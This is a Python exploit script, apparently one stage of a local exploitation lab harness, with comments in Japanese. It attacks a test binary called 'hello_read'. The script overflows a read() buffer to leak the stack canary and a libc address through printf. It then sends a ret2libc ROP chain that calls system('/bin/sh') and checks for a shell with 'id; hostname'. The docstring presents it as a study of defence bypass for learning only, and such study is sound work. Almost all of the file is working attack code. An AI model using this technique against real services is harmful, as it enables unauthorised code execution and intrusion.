"""exploit_read.py の段階。"""
from .common import *  # noqa: F401,F403

from . import marker as stage_marker
# -*- coding: utf-8 -*-
"""
hello_read (scanf の代わりに read(0,buf,512) を使った版) に対する PoC。

対象: cc -Wall -o hello_read hello_read.c
      → Full RELRO / Stack Canary / NX / PIE + ASLR（デフォルト防御フル）

hello.c と違うのは入力 API だけ:  scanf("%s",buf) → read(0,buf,512)。
出力は hello.c と同じ「安全な」 printf("%s\n", buf)。書式文字列バグは無い。

ポイント: scanf("%s") は読み込んだトークンを必ず NUL 終端するので、
カナリアの LSB(0x00) を上書きしても直後に NUL が入り、leak が止まる
(exploit_default.py で確認済み)。ところが read() は NUL 終端しない。
よって「buf の末尾に NUL を置かずに溢れさせる」と、安全な echo のはずの
printf("%s") が buf の先（カナリア・saved RIP=libc）まで読み出して漏らす。

手順:
  1) read で 265 バイト書く → buf[264]=canary LSB を上書き。printf が
     canary[1..7] を漏らす → カナリア確定（LSB は常に 0x00）。
  2) read で 280 バイト書く → canary/rbp を潰しつつ saved RIP(=libc) を漏らす
     → libc base 確定（leak - 0x2a601）。
  3) 正しいカナリアを埋めて溢れさせ、saved RIP に ret2libc(system("/bin/sh"))。
  4) PTY ソフト EOF で発火 → fd 0 は開いたまま → 対話シェル。

「メモリ破壊バグは同じでも、入力 API を read にしただけで leak 口が開く」例。
学習・検証目的のみ。
"""




BIN = "hello_read"
OFF_CANARY = 264
OFF_RIP = 280
# libc のベースはこの段階では /proc/<pid>/maps から取る（定数は使わない）
BAD = b"\n\x04"                  # canonical PTY: 行終端(NL) と VEOF だけ避ければよい






def _send_chunk(mfd, data):
    """canonical PTY に data を送り、Ctrl-D で read(2) に引き渡してから 1 行読む。"""
    os.write(mfd, data)
    time.sleep(0.1)
    os.write(mfd, b"\x04")        # VEOF: 溜まった data を read に渡す(EOF にはならない)
    time.sleep(0.1)
    return read_for(mfd).split(b"\n")[0]


def attempt(libc):
    m, s = pty.openpty()
    set_tty(s)
    p = subprocess.Popen(argv(BIN), stdin=s, stdout=s, stderr=s, close_fds=True)

    # 1) カナリア leak: buf[264]=LSB を 'B' で上書き、後続 7 バイト(canary[1..7])を漏らす
    echo = _send_chunk(m, b"A" * OFF_CANARY + b"B")
    if len(echo) < OFF_CANARY + 1 + 7:
        p.kill(); os.close(m); os.close(s); return None, "canary leak short"
    canary = u64(b"\x00" + echo[OFF_CANARY + 1:OFF_CANARY + 1 + 7])

    # 2) libc leak: buf を 280 バイト埋め、saved RIP(=libc) を漏らす
    echo = _send_chunk(m, b"A" * OFF_RIP)
    libc_bytes = echo[OFF_RIP:OFF_RIP + 6]
    if len(libc_bytes) < 6:
        p.kill(); os.close(m); os.close(s); return None, "libc leak short"
    libc.address = libc_base(p.pid)   # ゲストの libc は qemu プロセスの maps から取る
    if libc.address & 0xFFF:
        p.kill(); os.close(m); os.close(s); return None, f"base unaligned {hex(libc.address)}"

    rop = ROP(libc)
    pop_rdi = rop.find_gadget(["pop rdi", "ret"])[0]
    ret = rop.find_gadget(["ret"])[0]
    system = libc.sym["system"]
    binsh = next(libc.search(b"/bin/sh\x00"))

    # 3) 正しいカナリアを埋めて溢れさせ、ret2libc system("/bin/sh")
    payload = flat(
        b"A" * OFF_CANARY,
        p64(canary),
        p64(libc.address),            # saved rbp（有効な可読アドレス）
        p64(pop_rdi), p64(binsh), p64(ret), p64(system),
    )
    if any(b in BAD for b in payload):
        p.kill(); os.close(m); os.close(s); return None, "badchars(retry)"

    os.write(m, payload)
    time.sleep(0.1)
    os.write(m, b"\x04")              # payload を read に渡す（echo は canary LSB=00 で停止）
    time.sleep(0.1)
    read_for(m, 0.2)
    os.write(m, b"\x04")             # 次の read を EOF に → ループ脱出 → main ret → ret2libc
    time.sleep(0.3)

    # 4) 対話シェル
    os.write(m, f"id; hostname; echo {stage_marker(6)}\n".encode())
    time.sleep(0.4)
    out = read_for(m, 2.0)
    p.kill(); os.close(m); os.close(s)

    if stage_marker(6).encode() in out or b"uid=" in out:
        return (libc.address, canary, out), None
    return None, "no shell"


def main():
    elf = ELF(binary(BIN), checksec=False)
    libc = libc_elf()
    # 並列実行の負荷で 20 回とも外れたことがあるので、待ち時間と回数に余裕を持たせる
    for i in range(40):
        res, err = attempt(libc)
        if res:
            base, canary, out = res
            log.success("leaked canary = %#x", canary)
            log.success("libc base     = %#x", base)
            log.success("書式文字列バグ無し・read() の非 NUL 終端だけでデフォルト防御フルを破ったシェル(try %d):\n%s",
                        i, out.decode(errors="replace").strip())
            return
        log.info("try %d: %s", i, err)
    # pwntools の log.error は例外を投げる（トレースバックで落ちる）ので failure を使う
    log.failure("40 回試してシェルに届かなかった")
    return False


def run() -> bool:
    """段階を実行して成否だけを返す（CLI が RESULT 行を出す）。

    旧スクリプトの `main()` は「成功なら return 0 / 失敗なら return 1」のもの、
    何も返さず print で終わるもの、`sys.exit(0/1)` で終わるものが混在しているので、
    3つとも同じ意味に畳む（None は成功、SystemExit はそのコード）。
    """
    try:
        rc = main()
    except SystemExit as e:
        rc = e.code if isinstance(e.code, int) else (0 if e.code is None else 1)
    if rc is None:            # print だけで終わる段階は成功扱い
        return True
    if isinstance(rc, bool):  # True/False を返す段階（mprotect）
        return rc
    return rc == 0            # 0/1 を返す段階
